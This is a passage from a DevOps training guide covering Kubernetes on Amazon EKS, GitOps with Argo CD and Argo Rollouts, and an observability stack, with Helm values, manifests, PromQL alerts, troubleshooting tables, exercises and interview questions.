| **VPA** | Pod CPU/RAM sizing | Historical usage recommendations | Run **`Off`/`Initial`** recommendation mode on apps managed by HPA — never fight HPA on CPU! |
| **Karpenter / Cluster Autoscaler** | Worker Nodes | Unschedulable `Pending` pods | **Karpenter** provisions right-sized Graviton/Spot/GPU nodes in ~30–60s directly from EC2 API |
| **Affinity / Taints / Tolerations** | Placement | GPU nodes tainted `nvidia.com/gpu=true:NoSchedule` | Keep general web pods off expensive GPU instances! |
| **`topologySpreadConstraints`** | HA across AZs | `topologyKey: topology.kubernetes.io/zone` | Use `DoNotSchedule` for critical Tier-0 APIs |
| **`PodDisruptionBudget` (`PDB`)** | Voluntary drains | `minAvailable: 1` (or `66%`) | Protects uptime during EKS upgrades (`kubectl drain`) — never set `minAvailable: 100%` or drains hang forever! |

## 12.4 Helm 4, RBAC, NetworkPolicies & Amazon EKS 1.37

- **Helm 4 Status:** Released late 2025 with improved OCI support, WASM plugins, and structured `slog` logging. **Helm 3 security EOL is February 10, 2027**—migrate CI/CD templates to Helm 4 now. Always run `helm lint`, `helm template`, and `kubeconform -strict` before deployment.
- **RBAC Least Privilege:** Never bind `cluster-admin` to application `ServiceAccount`s. Set **`automountServiceAccountToken: false`** on every workload pod that does not call the Kubernetes API!
- **Default-Deny `NetworkPolicy`:** Kubernetes pods allow *all* pod-to-pod traffic by default! Deploy a baseline `policyTypes: ["Ingress", "Egress"]` default-deny policy per namespace, then whitelist only DNS (`UDP/TCP 53`), Gateway ingress, and specific DB/Kafka egress.
- **Pod Security Standards (`restricted`):** Enforce namespace label `pod-security.kubernetes.io/enforce: restricted` (`runAsNonRoot: true`, `allowPrivilegeEscalation: false`, `readOnlyRootFilesystem: true`, `capabilities.drop: ["ALL"]`, `seccompProfile.type: RuntimeDefault`).
- **Amazon EKS `1.37` Specifics:**
  - **AWS VPC CNI:** Every pod gets a real VPC subnet IP — always allocate **`/20` or `/19` private subnets** (or enable prefix delegation) so pod IP exhaustion never halts scaling!
  - **EKS Pod Identity vs. IRSA:** Prefer **EKS Pod Identity** for simpler multi-cluster IAM role associations without per-cluster OIDC provider ARN boilerplate.
  - **Release Strategy Comparison:** **RollingUpdate** (lowest cost, brief mixed-version window), **Blue-Green** (instant cutover, `2×` temp compute), **Canary** (progressive 5%→25%→50%→100% with PromQL metric gates — automated via Argo Rollouts in Phase 13!).

## 12.5 Kubernetes Production Troubleshooting Playbook

| Symptom | Most Likely Root Cause | First Diagnostic Command | Fix |
| :--- | :--- | :--- | :--- |
| **`CrashLoopBackOff` (`137`)** | cgroup v2 OOM kill (`limits.memory` too low) | `kubectl describe pod <p>` (Last State: `OOMKilled`) | Raise memory limit + tune JVM `MaxRAMPercentage=75.0` |
| **`CrashLoopBackOff` (`1`)** | App crash, missing env/Secret, bad config | `kubectl logs <p> --previous` | Fix config/secret; verify local `startupProbe` |
| **`ImagePullBackOff`** | Wrong digest, expired pull secret, Arm64/amd64 mismatch | `kubectl describe pod <p>` (Events) | Build multi-arch (`linux/amd64,linux/arm64`) + check ECR auth |
| **`Pending`** | Insufficient CPU/RAM/GPU, PVC unbound, taint mismatch | `kubectl describe pod <p>` (Events) | Inspect Karpenter `NodePool` limits & tolerations |
| **`502`/`503` on Service** | Label selector mismatch or failing `readinessProbe` | `kubectl get endpointslice -l kubernetes.io/service-name=<svc>` | Match selector labels & probe port/path |
| **External API slow (`~5s`)** | `ndots:5` DNS search-domain amplification | Exec `cat /etc/resolv.conf` inside debug pod | Set `dnsConfig.options: [{ name: ndots, value: "2" }]` |
| **Node upgrade drain stuck** | `PDB` blocks eviction (`minAvailable == replicas`) | `kubectl get pdb -A` | Lower `minAvailable` or scale `replicas + 1` |

---

<!-- SOURCE: chapters/phase_12_kubernetes/03_project_12_kubernetes_eks.md -->

# Phase 12 (Part 3) — Industry Project 12: Production Spring Boot on Amazon EKS

```mermaid
flowchart TB
    GW["Gateway API v1 (HTTPRoute / TLS 1.3)"] --> SVC["ClusterIP Service (order-service:8081)"]
    SVC --> DEP["Deployment (UID 10001, readOnlyRootFS, drop ALL, 3 probes, ndots:2)"]
    HPA["HPA (2..10 replicas @ 70% CPU)"] -.-> DEP
    PDB["PDB (minAvailable: 1)"] -.-> DEP
    NP["NetworkPolicy (default-deny Ingress + Egress)"] --- DEP
    DEP --> RDS["RDS PG18 Multi-AZ (EKS Pod Identity)"]
```

```text
projects/phase-12-kubernetes-eks/
├── charts/order-service/
│   ├── Chart.yaml
│   ├── values.yaml                        # PSS restricted defaults, HPA, PDB, Gateway API
│   └── templates/
│       ├── deployment.yaml                # 3 probes, maxUnavailable: 0, ndots: 2, zone spread
│       ├── service.yaml
│       ├── serviceaccount.yaml
│       ├── hpa.yaml
│       ├── pdb.yaml
│       ├── networkpolicy.yaml             # Default-deny Ingress + Egress
│       └── httproute.yaml                 # Gateway API v1 HTTPRoute (zero ingress-nginx!)
├── scripts/validate_k8s_chart.py          # Offline chart policy validator
└── tests/test_k8s_chart.py                # Automated unit test suite
```

## Key Helm Values (`charts/order-service/values.yaml`)

```yaml
replicaCount: 2
image:
  repository: ghcr.io/nexusflow/order-service
  tag: "sha-replace-me"
  digest: ""
  pullPolicy: IfNotPresent

gateway:
  enabled: true
  parentGatewayName: nexusflow-edge
  parentGatewayNamespace: gateway-system
  hostname: api.nexusflow.example
  pathPrefix: /api/v1/orders

resources:
  requests: { cpu: 250m, memory: 512Mi }
  limits: { memory: 768Mi }

podSecurityContext:
  runAsNonRoot: true
  runAsUser: 10001
  runAsGroup: 10001
  fsGroup: 10001
  seccompProfile: { type: RuntimeDefault }

containerSecurityContext:
  allowPrivilegeEscalation: false
  readOnlyRootFilesystem: true
  capabilities: { drop: ["ALL"] }
```

## Validation & Cluster Deployment Commands

```bash
# Offline policy validation & unit tests
python projects/phase-12-kubernetes-eks/scripts/validate_k8s_chart.py
python -m unittest discover -s projects/phase-12-kubernetes-eks/tests -v

# Live cluster with Helm 4
helm lint projects/phase-12-kubernetes-eks/charts/order-service
helm template order-service projects/phase-12-kubernetes-eks/charts/order-service | kubeconform -strict
helm upgrade --install order-service projects/phase-12-kubernetes-eks/charts/order-service -n nexusflow --create-namespace
```

---

<!-- SOURCE: chapters/phase_12_kubernetes/04_exercises_and_interviews.md -->

# Phase 12 (Part 4) — Exercises and Interview Preparation

## 12.6 Practical Exercises (Section H)
- **Beginner:** (1) Deploy `order-service` on `kind`/`minikube`/`k3s` and inspect `kubectl describe`; (2) compare `startupProbe`/`readinessProbe`/`livenessProbe`; (3) test `ConfigMap` vs `Secret`; (4) trigger `CrashLoopBackOff` and inspect `--previous` logs.
- **Intermediate:** (5) Render `charts/order-service` with `helm template` and validate via `kubeconform -strict`; (6) prove default-deny `NetworkPolicy` blocks unauthorized pod curls; (7) test `HPA` scaling under synthetic load; (8) write a `PDB` and run `kubectl drain --ignore-daemonsets`.
- **Advanced:** (9) Migrate a legacy `ingress-nginx` manifest to **Gateway API `HTTPRoute`**; (10) test **EKS Pod Identity** reading an AWS secret with zero static keys; (11) verify `restricted` PSS namespace label rejects privileged pods; (12) architect Karpenter `NodePool` mixing Spot/On-Demand + Graviton + GPU tainted nodes!

## 12.7 Interview Preparation (Section I)
1. **Why shouldn't `livenessProbe` hit the database?** A brief DB blip causes Kubernetes to kill *every* app pod simultaneously (retry storm!). Keep DB checks in **`readinessProbe`** (removes pod from Service endpoints safely) and keep `livenessProbe` strictly process-local!
2. **Why is `ingress-nginx` no longer recommended for new clusters?** Community `kubernetes/ingress-nginx` retired in **March 2026** with zero further CVE patches. Standardize on **Gateway API** (`Gateway`, `HTTPRoute`).
3. **Helm 3 vs Helm 4 status?** Helm 4 shipped late 2025 (WASM plugins, `slog`, OCI improvements); **Helm 3 security EOL is Feb 10, 2027**.
4. **Why set `resources.requests` and `limits` carefully on JVM pods?** Scheduler places pods based on **`requests`**; cgroup v2 enforces **`limits.memory`** (OOM `137`). Avoid tight `limits.cpu` on latency-sensitive APIs if CFS/cgroup throttling causes p99 spikes!
5. **EKS Pod Identity vs. IRSA?** Both grant per-pod IAM credentials via STS; **EKS Pod Identity** simplifies multi-cluster trust policies and eliminates per-cluster OIDC provider ARN boilerplate!
6. **How does `etcd` failure impact running pods?** Existing pods keep serving traffic via `kubelet`/`kube-proxy`, **but no scheduling, scaling, secret updates, or mutations work** until `etcd` quorum is restored!
7. **Why do EKS clusters need `/20` subnets?** AWS **VPC CNI** assigns every pod a real VPC ENI IP address; small `/24` subnets exhaust IPs rapidly!
8. **How does `readOnlyRootFilesystem: true` + `drop: [ALL]` + `Seccomp RuntimeDefault` protect clusters?** Blocks runtime tampering, SUID escalation, and unnecessary kernel syscalls—matching PSS `restricted`.

---

<!-- SOURCE: chapters/phase_12_kubernetes/05_phase12_summary_and_references.md -->

# Phase 12 Summary, Checkpoints, and Next Steps

- **All 36 of 36 topics completed:** Control plane (`apiserver`, `etcd`, `scheduler`, `controller-manager`), worker nodes (`kubelet`, `kube-proxy`/eBPF), workloads, storage, 3-probe hygiene, **Gateway API `v1`** (replacing retired `ingress-nginx`), **Helm 4**, HPA/VPA/Karpenter/PDB, RBAC, default-deny `NetworkPolicy`, PSS `restricted`, **EKS `1.37` / K8s `v1.38`**, Pod Identity, and troubleshooting.
- **Project 12:** `projects/phase-12-kubernetes-eks/` — validated offline via `validate_k8s_chart.py` and `tests/test_k8s_chart.py`.
- **Next:** Proceed to **Phase 13 — GitOps and Modern Deployment Engineering** with **Argo CD `v3.6.7`**, Kustomize, and Argo Rollouts progressive delivery.

---

<!-- SOURCE: chapters/phase_13_gitops/01_part1_gitops_argocd_rollouts.md -->

# Phase 13 — GitOps and Modern Deployment Engineering

> **Verified Phase 13 Baseline (December 2026):**  
> **Argo CD:** **`v3.6.7`** (Dec 15, 2026 — install via `kubectl apply --server-side --force-conflicts`)  
> **Progressive Delivery:** **Argo Rollouts** (Canary / Blue-Green + Prometheus `AnalysisTemplate`)  
> **Templating:** **Kustomize** (`base` + `overlays`) & **Helm 4**  
> **Companion Project:** `projects/phase-13-gitops-argocd/`

---

## 13.1 OpenGitOps Principles & Argo CD Internal Architecture

Push-based CI deployments require storing powerful `cluster-admin` kubeconfigs inside GitHub/Jenkins runners. **GitOps** inverts the trust boundary so the cluster **pulls** desired state continuously.

### The 4 OpenGitOps Principles

1. **Declarative:** The entire desired runtime topology (Deployments, Services, Gateway routes, RBAC, secrets references) is declared in versioned manifests — zero imperative `kubectl set image` scripts.
2. **Versioned and Immutable:** Git provides atomic commit history, PR review (`CODEOWNERS`), cryptographic commit signing, and one-command `git revert` rollbacks.
3. **Pulled Automatically:** Software agents inside the cluster pull approved manifests from Git over outbound HTTPS/SSH — **CI never receives inbound cluster-admin credentials!**
4. **Continuously Reconciled:** Controllers constantly diff **desired state** (Git) vs. **actual state** (Kubernetes API), surfacing drift (`OutOfSync`) and optionally self-healing manual `kubectl edit` mistakes automatically.

```mermaid
flowchart TB
    DEV["Developer PR -> CI Builds & Signs Image Digest"] --> GIT["GitOps Config Repo (Helm / Kustomize + Rulesets)"]
    GIT -- "Pull / Webhook" --> RS["argocd-repo-server (Renders Helm / Kustomize -> YAML)"]
    RS --> CTRL["argocd-application-controller (Diffs Desired vs Live, Reconciles)"]
    CTRL --> K8S["Kubernetes API (dev / staging / prod)"]
    API["argocd-server (UI / CLI / SSO / RBAC)"] <--> CTRL
    OPS["Platform Engineer"] --> API
```

- **Install (`v3.6.7`):** Use **Server-Side Apply** (`kubectl apply -n argocd --server-side --force-conflicts -f https://raw.githubusercontent.com/argoproj/argo-cd/v3.6.7/manifests/install.yaml`) because modern CRDs exceed classic client-side `last-applied-configuration` 256 KB annotation limits!

## 13.2 Repository Structure, Helm vs. Kustomize & Multi-Env Promotion

- **Separate App Repo vs. GitOps Repo:** Keeps application CI commits from triggering recursive loops and enforces distinct permissions (developers push code freely; only CI/approvers merge image-digest bumps into `prod`).
- **Kustomize vs. Helm 4:**

| Criteria | **Kustomize** | **Helm 4** | **Combined (Recommended!)** |
| :--- | :--- | :--- | :--- |
| **Mechanism** | Patch-based YAML overlays (`base` + `overlays/{dev,staging,prod}`) | Go-templated versioned chart packages | Helm chart rendered via Kustomize/Argo `Application` values |
| **Strength** | Zero template escaping bugs; native in `kubectl kustomize` | Reusable packaged releases across 50 services & vendor apps | Clean separation: vendor/app packaging + env patching |
| **Pitfall** | Duplicating patches if bases diverge | Complex nested `{{- if }}` templates hard to debug | Slightly more cognitive surface — keep overlays minimal |

## 13.3 Sync Lifecycle, Drift, Rollbacks, Security & Progressive Delivery

- **Sync Policies & Options:**
  - **`prune: true`** deletes cluster resources removed from Git (*use with care* on PVCs/Databases — protect stateful resources with `argocd.argoproj.io/sync-options: Prune=false`!).
  - **`selfHeal: true`** automatically reverts manual `kubectl scale` / `kubectl edit` drift back to Git!
  - **`ServerSideApply=true`** resolves field-manager conflicts and large CRD updates cleanly.
  - **Sync Waves (`argocd.argoproj.io/sync-wave: "-1"`):** Run schema migration `Job` (`PreSync` hook) *before* rolling out new Deployment pods (`0`).
- **Progressive Delivery (Argo Rollouts):** Replaces all-at-once rolling updates with controlled traffic shifting (`10% → pause → 50% → pause → 100%`) integrated with **Gateway API** weights and Prometheus **`AnalysisTemplate`** queries — aborting and rolling back automatically if p99 latency or 5xx burn rate breaches SLO thresholds!
- **GitOps Security:**
  - Scope every team inside an **`AppProject`** (`clusterResourceWhitelist: []`, allowed `destinations`, allowed `sourceRepos`).
  - **Never commit plaintext Secrets to Git!** Store references only (`ExternalSecret` synced by **ESO + Vault/OpenBao**, Phase 15, or SOPS/Sealed Secrets).
  - Require **GitHub Rulesets + `CODEOWNERS`** approvals on `overlays/prod/` PRs (Phase 03).

## 13.4 Trade-Off Analysis & Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Command | Fix |
| :--- | :--- | :--- | :--- |
| **`OutOfSync` stuck forever** | Mutating webhook / HPA modifying a Git-managed field | `argocd app diff <app>` | Add `ignoreDifferences` (e.g., `/spec/replicas` for HPA) |
| **Stuck `Progressing` / `Degraded`** | Failing `readinessProbe`, `ImagePullBackOff`, or hook deadlock | `kubectl describe rollout/deploy` + `argocd app get <app>` | Fix image/probe or revert Git commit |
| **`ComparisonError`** | Invalid Helm/Kustomize syntax or private repo auth failure | `argocd repo list` + `argocd-repo-server` logs | Fix template; test `kustomize build` in CI PRs |
| **App won't delete (hung)** | `resources-finalizer.argocd.argoproj.io` blocked on orphaned CRD/PVC | `kubectl get app <app> -o yaml` | Resolve blocked child resource before removing finalizer |
| **Rollout stuck paused** | Manual promotion gate or missing Prometheus metric query | `kubectl argo rollouts get rollout <name> -w` | Promote or inspect `AnalysisRun` failure logs |

---

<!-- SOURCE: chapters/phase_13_gitops/02_project_13_gitops_argocd.md -->

# Phase 13 (Part 2) — Industry Project 13: GitHub + Argo CD + Rollouts

```text
projects/phase-13-gitops-argocd/
├── argocd/
│   ├── appproject-nexusflow.yaml          # Scoped RBAC (clusterResourceWhitelist: [])
│   └── applicationset-envs.yaml           # Multi-env generator (dev / staging / prod)
├── kustomize/
│   ├── base/{deployment,service,kustomization}.yaml
│   └── overlays/{dev,staging,prod}/kustomization.yaml
├── rollouts/order-service-rollout.yaml    # Canary 10% -> 50% -> 100%, PSS restricted
├── scripts/validate_gitops.py             # Offline policy checker
└── tests/test_gitops.py                   # Automated unit test suite
```

## Companion Manifests (`argocd/applicationset-envs.yaml` & `rollouts/order-service-rollout.yaml`)

```yaml
apiVersion: argoproj.io/v1alpha1
kind: ApplicationSet
metadata:
  name: nexusflow-order-service
  namespace: argocd
spec:
  goTemplate: true
  generators:
    - list:
        elements:
          - env: dev
            autoSync: "true"
          - env: staging
            autoSync: "true"
          - env: prod
            autoSync: "false"
  template:
    metadata:
      name: "order-service-{{.env}}"
    spec:
      project: nexusflow
      source:
        repoURL: "https://github.com/rohitlavate97/devops-guide.git"
        targetRevision: main
        path: "projects/phase-13-gitops-argocd/kustomize/overlays/{{.env}}"
      destination:
        server: "https://kubernetes.default.svc"
        namespace: "nexus-{{.env}}"
      syncPolicy:
        automated:
          prune: true
          selfHeal: true
        syncOptions: [CreateNamespace=true, ServerSideApply=true]
```

> [!NOTE]
> **Production Hardening Note on `applicationset-envs.yaml`:** The sample declares an `autoSync: "false"` label for `prod` alongside `syncPolicy.automated` to keep the example compact. In strict regulated production, split `prod` into a **separate `Application` / `ApplicationSet` omitting `automated:`** so syncs wait for an explicit change-window approval!

## Execution & Offline Validation

```bash
python projects/phase-13-gitops-argocd/scripts/validate_gitops.py
python -m unittest discover -s projects/phase-13-gitops-argocd/tests -v

# On a live Kubernetes cluster (Argo CD v3.6.7)
kubectl create namespace argocd
kubectl apply -n argocd --server-side --force-conflicts \
  -f https://raw.githubusercontent.com/argoproj/argo-cd/v3.6.7/manifests/install.yaml
kubectl apply -f projects/phase-13-gitops-argocd/argocd/appproject-nexusflow.yaml
kubectl apply -f projects/phase-13-gitops-argocd/argocd/applicationset-envs.yaml
```

---

<!-- SOURCE: chapters/phase_13_gitops/03_exercises_and_interviews.md -->

# Phase 13 (Part 3) — Exercises and Interview Preparation

## 13.3 Exercises (Section H)
- **Beginner:** (1) Install Argo CD `v3.6.7` on `kind`/`k3s`; (2) inspect `OutOfSync` after `kubectl scale`; (3) explain `prune` vs `selfHeal`; (4) compare `base` + `overlays` in `kubectl kustomize`.
- **Intermediate:** (5) Apply `appproject-nexusflow.yaml` and confirm unauthorized namespace sync fails; (6) deploy `applicationset-envs.yaml` generating `dev`/`staging`/`prod`; (7) perform a `git revert` rollback; (8) add a sync-wave `-1` DB migration Job.
- **Advanced:** (9) Wire **Argo Rollouts** Canary + Prometheus `AnalysisTemplate` error-rate abort (Phase 14); (10) enable GitHub commit-signature verification in Argo CD `AppProject`; (11) add Phase 07 CI job updating only `overlays/dev` image digest; (12) troubleshoot a stuck `ComparisonError` via `argocd-repo-server` logs.

## 13.4 Interview Preparation (Section I)
1. **Push CI/CD vs. Pull GitOps?** Push gives external CI runners cluster-admin tokens and misses post-deploy drift; Pull GitOps keeps credentials inside the cluster, eliminates drift continuously, and makes Git the immutable audit log.
2. **Why `git revert` instead of `argocd app rollback`?** With `selfHeal: true`, manual rollback is immediately overwritten by Git's desired state!
3. **Why separate app code and GitOps manifest repos?** Avoids infinite CI loops and enforces least-privilege separation between coding and prod release approval.
4. **How does `ApplicationSet` improve on App-of-Apps?** Generates N `Application` objects declaratively via `list`/`git`/`clusters` generators without hand-maintaining boilerplate YAML per environment.
5. **What does `argocd.argoproj.io/sync-wave` solve?** Deterministic ordering (namespaces/CRDs `-2`, secrets/migrations `-1`, apps `0`, post-checks `1`).
6. **Canary vs. Blue-Green?** Canary exposes a small % of live users first with metric-gated auto-abort (minimal blast radius); Blue-Green runs 2 full stacks for instant swap (2× compute cost!).

---

<!-- SOURCE: chapters/phase_13_gitops/04_phase13_summary_and_references.md -->

# Phase 13 Summary, Checkpoints, and Next Steps

- **All 17 of 17 topics completed:** OpenGitOps 4 principles, **Argo CD `v3.6.7`** Server-Side Apply, `AppProject` RBAC, `ApplicationSet`, Kustomize `base`/`overlays` vs Helm 4, `prune`/`selfHeal`/`ignoreDifferences`, sync waves, **Argo Rollouts** canary progressive delivery, rollback via `git revert`, and drift troubleshooting.
- **Project 13:** `projects/phase-13-gitops-argocd/` — offline validator + unit test suite passing.
- **Next:** Proceed to **Phase 14 — Monitoring, Logging and Observability** to instrument metrics, logs, traces, Golden Signals, and multi-window SLO burn-rate alerts.

---

<!-- SOURCE: chapters/phase_14_observability/01_part1_observability_promql_slo.md -->

# Phase 14 — Monitoring, Logging and Observability

> **Verified Phase 14 Baseline (December 2026):**  
> **Prometheus:** **`v3.17.0`** (`3.13 LTS` branch) | **Grafana:** **`v13.4.1`** | **Loki:** **`v3.7.11`** | **OpenTelemetry Collector:** **`v0.167.0`**  
> **Companion Stack:** Jaeger (traces), Alertmanager, OpenSearch / ELK (compliance/full-text comparison)  
> **Companion Project:** `projects/phase-14-observability/`

---

## 14.1 Monitoring vs. Observability & The Three Telemetry Pillars

**Monitoring** answers *"Is a known threshold broken?"* (disk > 85%, HTTP 5xx > 1%). **Observability** answers *"Why is this unknown, novel failure happening right now?"* by correlating **high-cardinality structured signals** across every microservice hop.

| Pillar | What It Stores | Primary Cost Driver | NexusFlow Engine |
| :--- | :--- | :--- | :--- |
| **Metrics** | Numeric time-series (`counter`, `gauge`, `histogram`) | **Label cardinality** (never put `user_id`/`request_id` in labels!) | **Prometheus `v3.17.0`** + **Grafana `v13.4.1`** |
| **Logs** | Timestamped structured JSON event records | Ingestion volume + retention + indexing RAM | **Loki `v3.7.11`** (label-indexed) / **ELK–OpenSearch** (full-text) |
| **Traces** | Request DAG spans across services (`traceparent` W3C) | Spans/sec — mitigate with **tail-based sampling** (`1–5%` OK, `100%` errors!) | **OpenTelemetry `v0.167.0`** → **Jaeger** / **Langfuse `v4`** |

```mermaid
flowchart TB
    APP["Spring Boot (Micrometer) + FastAPI + Nodes + vLLM"] -- "OTLP gRPC :4317 / HTTP :4318" --> OTEL["OTel Collector v0.167.0 (memory_limiter + batch)"]
    OTEL -- "OTLP HTTP" --> PROM["Prometheus v3.17.0 (--web.enable-otlp-receiver)"]
    OTEL -- "OTLP HTTP" --> LOKI["Loki v3.7.11 (Low-Cost Log Chunks on S3)"]
    OTEL -- "OTLP gRPC" --> JGR["Jaeger / Tempo (Distributed Traces)"]
    PROM --> AM["Alertmanager (Group / Dedup / Route -> PagerDuty / Slack)"]
    PROM --> GRAF["Grafana v13.4.1 (Golden Signals, JVM, SLO Dashboards)"]
    LOKI --> GRAF
    JGR --> GRAF
```

## 14.2 PromQL, Golden Signals, JVM/Infra Metrics & ELK vs. Loki

- **Four Golden Signals (Google SRE):**
  1. **Latency** — always use **`histogram_quantile(0.99, ...)`**, *never* averages (averages hide 10-second tail outages!).
  2. **Traffic** — `sum(rate(http_server_requests_seconds_count[5m]))` (RPS).
  3. **Errors** — ratio of `5xx` (or semantic failures) over total requests.
  4. **Saturation** — cgroup v2 CPU/RAM/PSI, JVM GC pause %, DB connection pool %, GPU KV-cache %.
- **Essential Spring Boot JVM Metrics:** `jvm_memory_used_bytes{area="heap"}`, `jvm_gc_pause_seconds_max`, `hikaricp_connections_active` / `pending` (pool exhaustion silently causes timeouts with low CPU!), and `http_server_requests_seconds_bucket`.
- **Essential Infrastructure Metrics (node_exporter):** CPU idle/`iowait`, memory available, filesystem free bytes **AND free inodes**, network drops/retransmits, and `/proc/pressure/*` PSI stalls.
- **Loki `v3.7` vs. ELK / OpenSearch (Elasticsearch + Logstash + Kibana):**

| Dimension | **Grafana Loki `v3.7.11`** | **ELK / OpenSearch** |
| :--- | :--- | :--- |
| **Indexing Model** | Indexes **labels only** (`env`, `service`, `level`), compresses raw chunks in S3 | Inverted Lucene full-text index across every field |
| **Storage & RAM Cost** | **5–10× cheaper** for high-volume K8s logs | High JVM heap + SSD footprint |
| **Query Strength** | Fast scoped LogQL filters | Instant arbitrary full-text regex & SIEM/compliance analytics |
| **Best Role** | Default cloud-native Kubernetes log backend | Regulated audit/SIEM search & legacy Lucene teams |

## 14.3 SLIs, SLOs, SLAs & Multi-Window Burn-Rate Alerting

- **SLI** (measured ratio, e.g., `good_requests / total_requests`), **SLO** (internal target over 30 days, e.g., `99.95%` = `21.6 min` allowed downtime), **SLA** (external contractual penalty target, always looser than SLO, e.g., `99.9%`).
- **Why Naive Static Alerts Fail:** Alerting on `error_rate > 0.1%` for `1m` pages on every transient restart. Alerting on **multi-window burn rate** (`14.4×` budget consumed across *both* `1h` AND `5m` windows!) catches rapid outages within 2 minutes and resets automatically once recovered—eliminating pager fatigue!

```promql
# Fast-burn SEV-1 page for 99.9% SLO (error budget = 0.001)
(
  sum(rate(http_server_requests_seconds_count{status=~"5.."}[5m]))
    / sum(rate(http_server_requests_seconds_count[5m]))
) > (14.4 * 0.001)
and
(
  sum(rate(http_server_requests_seconds_count{status=~"5.."}[1h]))
    / sum(rate(http_server_requests_seconds_count[1h]))
) > (14.4 * 0.001)
```

## 14.4 Observability Pitfalls & Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Step | Fix |
| :--- | :--- | :--- | :--- |
| **Prometheus OOM / TSDB spike** | High-cardinality label (`user_id`, `path` with raw UUIDs) | Status → TSDB Status (`Top 10 series count`) | Normalize URL templates (`/orders/{id}`); drop high-card labels in OTel |
| **OTel Collector OOM kills** | Unbounded spike without `memory_limiter` | Collector logs + `otelcol_processor_refused_metric_points` | Keep `memory_limiter` **first** in every pipeline |
| **Traces disconnected across services** | W3C `traceparent` header dropped by proxy/Kafka | Inspect HTTP headers between hops | Forward `traceparent` in Spring RestClient/WebClient/FastAPI/Kafka |
| **Loki `429 Ingestion rate exceeded`** | Debug log loop or noisy health-check access logs | Loki distributor metrics + pod log volume | Suppress `/actuator/health` logs; sample info logs; rate-limit tenants |
| **Alert storm during AZ outage** | Missing Alertmanager `group_by` / `inhibit_rules` | Inspect Alertmanager UI silenced/grouped alerts | Group by `[alertname, service, env]`; inhibit child alerts on cluster down |

---

<!-- SOURCE: chapters/phase_14_observability/02_project_14_observability.md -->

# Phase 14 (Part 2) — Industry Project 14: Unified Observability Stack

```text
projects/phase-14-observability/
├── alertmanager/alertmanager.yml        # Alert routing, grouping & deduplication
├── docker-compose.yml                   # Prom 3.17, Grafana 13.4, Loki 3.7, OTel 0.167, Jaeger
├── otel/otel-collector-config.yaml      # Unified OTLP receivers, memory_limiter, batch & fan-out
├── prometheus/
│   ├── alerts.yml                       # Multi-window SLO burn-rate + p99 + disk rules
│   └── prometheus.yml                   # Scrape & rule configuration
├── scripts/validate_obs.py              # Offline stack policy validator
└── tests/test_obs.py                    # Automated unit test suite
```

## Unified OTel Pipeline (`projects/phase-14-observability/otel/otel-collector-config.yaml`)

```yaml
receivers:
  otlp:
    protocols:
      grpc: { endpoint: 0.0.0.0:4317 }
      http: { endpoint: 0.0.0.0:4318 }

processors:
  memory_limiter:
    check_interval: 5s
    limit_mib: 400
  batch:
    timeout: 5s
    send_batch_size: 1024

exporters:
  otlphttp/prometheus:
    endpoint: http://prometheus:9090/api/v1/otlp
  otlphttp/loki:
    endpoint: http://loki:3100/otlp
  otlp/jaeger:
    endpoint: jaeger:4317
    tls: { insecure: true }

service:
  pipelines:
    metrics: { receivers: [otlp], processors: [memory_limiter, batch], exporters: [otlphttp/prometheus] }
    logs:    { receivers: [otlp], processors: [memory_limiter, batch], exporters: [otlphttp/loki] }
    traces:  { receivers: [otlp], processors: [memory_limiter, batch], exporters: [otlp/jaeger] }
```

## Validation & Local Stack Launch

```bash
python projects/phase-14-observability/scripts/validate_obs.py
python -m unittest discover -s projects/phase-14-observability/tests -v

# Live local launch (requires Docker Engine)
docker compose -f projects/phase-14-observability/docker-compose.yml up -d
# Grafana: http://127.0.0.1:3000 | Prometheus: http://127.0.0.1:9090 | Jaeger: http://127.0.0.1:16686
```

- **Production TLS Note:** The local Compose OTel exporter uses `insecure: true` for isolated container-bridge testing. Enable **mTLS/TLS** between app agents, gateway collectors, and remote backends in production!

---

<!-- SOURCE: chapters/phase_14_observability/03_exercises_and_interviews.md -->

# Phase 14 (Part 3) — Exercises and Interview Preparation

## 14.4 Exercises (Section H)
- **Beginner:** (1) Define Golden Signals for `order-service`; (2) write PromQL for 5m req/s and p95 latency; (3) contrast SLI vs SLO vs SLA; (4) explain Counter vs Gauge vs Histogram.
- **Intermediate:** (5) Boot `projects/phase-14-observability` and inspect Prometheus targets & OTel pipeline; (6) trigger `HighErrorBurnRate` alert and confirm Alertmanager deduplication; (7) pivot from a Jaeger trace to Loki log by `trace_id`; (8) tune Loki labels to prevent cardinality explosion.
- **Advanced:** (9) Implement multi-window burn-rate alerts (Google SRE workbook); (10) instrument Phase 02 Spring Boot service with **OpenTelemetry Java Agent** exporting OTLP; (11) wire Prometheus `AnalysisTemplate` into Phase 13 Argo Rollouts Canary; (12) estimate ELK vs Loki 30-day storage cost for 100 GB/day logs.

## 14.5 Interview Preparation (Section I)
1. **Why p95/p99 instead of average latency?** Averages hide tail latency: if 99% take 20ms and 1% take 10s, average looks fine while 1 in 100 checkouts times out!
2. **What causes Prometheus cardinality explosions?** Placing unbounded values (`user_id`, `email`, `request_id`, dynamic paths) in metric labels spawns millions of time series and OOMs RAM.
3. **ELK vs. Loki?** ELK gives full-text inverted-index speed at higher RAM/disk cost; Loki indexes only low-cardinality labels + stores compressed chunks in S3—dramatically cheaper for cloud-native logs.
4. **Why OpenTelemetry instead of vendor SDKs?** Vendor-neutral OTLP instrumentation avoids lock-in—switch backends (Jaeger → Tempo → Datadog → Honeycomb) by changing *only* the OTel Collector exporter config!
5. **Explain error budgets.** If SLO = 99.9%, error budget = 0.1% (~43.8m/mo). When budget is healthy, ship features rapidly; when exhausted, freeze risky launches and invest in reliability!

---

<!-- SOURCE: chapters/phase_14_observability/04_phase14_summary_and_references.md -->

# Phase 14 Summary, Checkpoints, and Next Steps

- **All 24 of 24 topics completed:** Metrics/logs/traces, **Prometheus `v3.17.0`**, PromQL, **Grafana `v13.4.1`**, Alertmanager, **Loki `v3.7.11`** vs **ELK/OpenSearch**, **OpenTelemetry `v0.167.0`**, Jaeger, JVM/HikariCP/infra metrics, Golden Signals, SLIs/SLOs/SLAs, multi-window burn-rate alerts, and troubleshooting.
- **Project 14:** `projects/phase-14-observability/` — offline validator + unit test suite passing.
- **Next:** Proceed to **Phase 15 — DevSecOps and Software Supply Chain Security** to lock down artifacts, secrets, images, and cluster admission policies.

---

<!-- SOURCE: chapters/phase_15_devsecops/01_part1_devsecops_supply_chain_pac.md -->

# Phase 15 — DevSecOps and Software Supply Chain Security

> **Verified Phase 15 Baseline (December 2026):**  
